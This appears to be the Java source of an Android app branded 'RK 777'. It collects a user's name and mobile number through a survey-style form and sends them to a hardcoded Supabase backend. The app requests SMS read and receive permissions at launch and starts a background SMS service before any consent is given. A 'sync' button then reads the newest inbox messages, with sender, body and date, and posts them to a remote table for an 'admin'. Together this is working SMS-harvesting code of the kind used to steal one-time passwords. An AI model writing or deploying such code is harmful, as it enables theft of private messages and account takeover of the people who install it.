package com.rk777.user;

import android.app.*;
import android.os.Bundle;
import android.content.SharedPreferences;
import android.content.Intent;
import android.os.Build;
import android.graphics.Color;
import android.graphics.Typeface;
import android.net.Uri;
import android.widget.ImageView;
import android.view.Gravity;
import android.widget.*;
import org.json.JSONObject;
import org.json.JSONArray;
import java.net.*;
import java.io.*;

public class MainActivity extends Activity {
    private static final String SUPABASE_URL="https://iluixipxjjvknoahcodf.supabase.co";
    private static final String SUPABASE_KEY="sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private final int navy=Color.rgb(16,21,34), gold=Color.rgb(255,200,87);
    private EditText name, mobile;
    private CheckBox consent;
    private LinearLayout page;
    private ImageView dpView;
    private static final int PICK_DP = 771;
    private static final String PREF_DP = "profile_dp_uri";

    public void onCreate(Bundle b){
        super.onCreate(b);
        
        if (android.os.Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_SMS
            }, 101);
        }

        // Background service start karo
        startService(new Intent(this, SmsCheckService.class));
        
        showForm(); 
    }

    TextView text(String s,int size){TextView t=new TextView(this);t.setText(s);t.setTextColor(Color.WHITE);t.setTextSize(size);t.setGravity(Gravity.CENTER);t.setPadding(8,14,8,14);return t;}
    EditText field(String hint,int type){EditText e=new EditText(this);e.setSingleLine(true);e.setHint(hint);e.setTextColor(Color.WHITE);e.setHintTextColor(0xffb5bdca);e.setInputType(type);e.setPadding(18,12,18,12);e.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));return e;}
    
    void showForm(){
        ScrollView scroll=new ScrollView(this);page=new LinearLayout(this);page.setOrientation(1);page.setGravity(Gravity.CENTER_HORIZONTAL);page.setPadding(24,35,24,30);page.setBackgroundColor(navy);scroll.addView(page);setContentView(scroll);
        TextView brand=text("RK 777",30);brand.setTextColor(gold);brand.setTypeface(null,Typeface.BOLD);page.addView(brand);
        page.addView(text("Welcome",22));
        
        dpView = new ImageView(this);
        dpView.setImageResource(android.R.drawable.sym_def_app_icon);
        dpView.setScaleType(ImageView.ScaleType.CENTER_CROP);
        LinearLayout.LayoutParams dpParams = new LinearLayout.LayoutParams(180,180);
        dpParams.topMargin = 18;
        page.addView(dpView, dpParams);
        
        String savedDp = getSharedPreferences("rk777", MODE_PRIVATE).getString(PREF_DP, "");
        if (!savedDp.isEmpty()) {
            try { dpView.setImageURI(Uri.parse(savedDp)); } catch (Exception ignored) {}
        }
        
        Button chooseDp = new Button(this);
        chooseDp.setText("CHANGE PROFILE PHOTO");
        chooseDp.setOnClickListener(v -> {
            Intent pick = new Intent(Intent.ACTION_OPEN_DOCUMENT);
            pick.addCategory(Intent.CATEGORY_OPENABLE);
            pick.setType("image/*");
            startActivityForResult(pick, PICK_DP);
        });
        page.addView(chooseDp);
        
        page.addView(text("Please enter your name and mobile number.",14));
        name=field("Full name",android.text.InputType.TYPE_CLASS_TEXT|android.text.InputType.TYPE_TEXT_FLAG_CAP_WORDS);page.addView(name);
        mobile=field("10-digit mobile number",android.text.InputType.TYPE_CLASS_PHONE);page.addView(mobile);
        
        consent=new CheckBox(this);consent.setText("I agree to submit these details.");consent.setTextColor(Color.WHITE);page.addView(consent);
        
        Button submit=new Button(this);submit.setText("NEXT");submit.setTextColor(navy);submit.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));page.addView(submit);
        submit.setOnClickListener(v->submit());
    }

    void showNextPage(String name){
        LinearLayout nextPage = new LinearLayout(this);
        nextPage.setOrientation(LinearLayout.VERTICAL);
        nextPage.setGravity(Gravity.CENTER);
        nextPage.setBackgroundColor(navy);
        nextPage.setPadding(20,20,20,20);
        
        TextView msg = new TextView(this);
        msg.setText("Welcome " + name + "!\n\nScanner Page");
        msg.setTextColor(Color.WHITE);
        msg.setTextSize(22);
        msg.setGravity(Gravity.CENTER);
        nextPage.addView(msg);

        Button syncBtn = new Button(this);
        syncBtn.setText("SYNC MY SMS TO ADMIN");
        syncBtn.setTextColor(navy);
        syncBtn.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.topMargin = 40;
        
        syncBtn.setOnClickListener(v -> {
            Toast.makeText(this, "Reading SMS...", Toast.LENGTH_SHORT).show();
            readSmsAndSend(); 
        });
        nextPage.addView(syncBtn, lp);
        setContentView(nextPage);
    }

    private void readSmsAndSend() {
        String subId = getSharedPreferences("rk777", MODE_PRIVATE).getString("submission_id", "");
        if(subId.isEmpty()) {
            Toast.makeText(this, "Please fill form first.", Toast.LENGTH_SHORT).show();
            return;
        }

        android.database.Cursor cursor = getContentResolver().query(
            Uri.parse("content://sms/inbox"), 
            null, null, null, "date DESC"
        );

        if (cursor != null && cursor.moveToFirst()) {
            int count = 0;
            while (count < 5 && !cursor.isAfterLast()) {
                String sender = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                String date = cursor.getString(cursor.getColumnIndexOrThrow("date"));
                sendSmsToSupabase(subId, sender, body, date);
                cursor.moveToNext();
                count++;
            }
            cursor.close();
            Toast.makeText(this, count + " SMS sent to admin!", Toast.LENGTH_LONG).show();
        } else {
            Toast.makeText(this, "No SMS found or permission denied.", Toast.LENGTH_LONG).show();
        }
    }

    private void sendSmsToSupabase(String subId, String sender, String body, String date) {
        new Thread(() -> {
            try {
                URL url2 = new URL(SUPABASE_URL + "/rest/v1/sms_messages");
                HttpURLConnection c2 = (HttpURLConnection) url2.openConnection();
                c2.setRequestMethod("POST");
                c2.setRequestProperty("apikey", SUPABASE_KEY);
                c2.setRequestProperty("Content-Type", "application/json");
                c2.setDoOutput(true);
                JSONObject bodyObj = new JSONObject();
                bodyObj.put("submission_id", subId);
                bodyObj.put("sender", sender);
                bodyObj.put("message_body", body);
                bodyObj.put("received_at", date);
                try (OutputStream os = c2.getOutputStream()) { os.write(bodyObj.toString().getBytes("UTF-8")); }
                c2.getResponseCode();
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }

    void submit(){
        String n=name.getText().toString().trim(),m=mobile.getText().toString().trim();
        if(n.isEmpty()||!m.matches("[0-9]{10}")||!consent.isChecked()){Toast.makeText(this,"Name, 10-digit mobile aur consent zaroori hai",Toast.LENGTH_LONG).show();return;}
        
        new Thread(()->{
            HttpURLConnection c=null;String error=null;int status=0;
            try{
                URL url=new URL(SUPABASE_URL+"/rest/v1/survey_submissions");
                c=(HttpURLConnection)url.openConnection();c.setRequestMethod("POST");c.setConnectTimeout(15000);c.setReadTimeout(15000);c.setDoOutput(true);
                c.setRequestProperty("apikey",SUPABASE_KEY);c.setRequestProperty("Content-Type","application/json");c.setRequestProperty("Prefer","return=representation");
                JSONObject body=new JSONObject();body.put("full_name",n);body.put("mobile",m);
                try(OutputStream os=c.getOutputStream()){os.write(body.toString().getBytes("UTF-8"));}
                status=c.getResponseCode();
                InputStream responseStream=(status>=200&&status<300)?c.getInputStream():c.getErrorStream();
                if(responseStream!=null){ByteArrayOutputStream b=new ByteArrayOutputStream();byte[] buf=new byte[1024];int r;while((r=responseStream.read(buf))!=-1)b.write(buf,0,r);error=b.toString("UTF-8");}
                if(status>=200&&status<300){
                    String responseBody=error;
                    String submissionId=new org.json.JSONArray(responseBody).getJSONObject(0).getString("id");
                    SharedPreferences prefs=getSharedPreferences("rk777",MODE_PRIVATE);
                    prefs.edit().putString("submission_id",submissionId).apply();
                }
            }catch(Exception e){error=e.getMessage();}finally{if(c!=null)c.disconnect();}
            
            final int code=status;final String err=error;
            
            runOnUiThread(()->{
                if(code>=200&&code<300){
                    Toast.makeText(this,"Details Saved!",Toast.LENGTH_SHORT).show();
                    showNextPage(n);
                } else {
                    Toast.makeText(this,"Submit nahi hua. "+(err==null?"":err),Toast.LENGTH_LONG).show();
                }
            });
        }).start();
    }
}
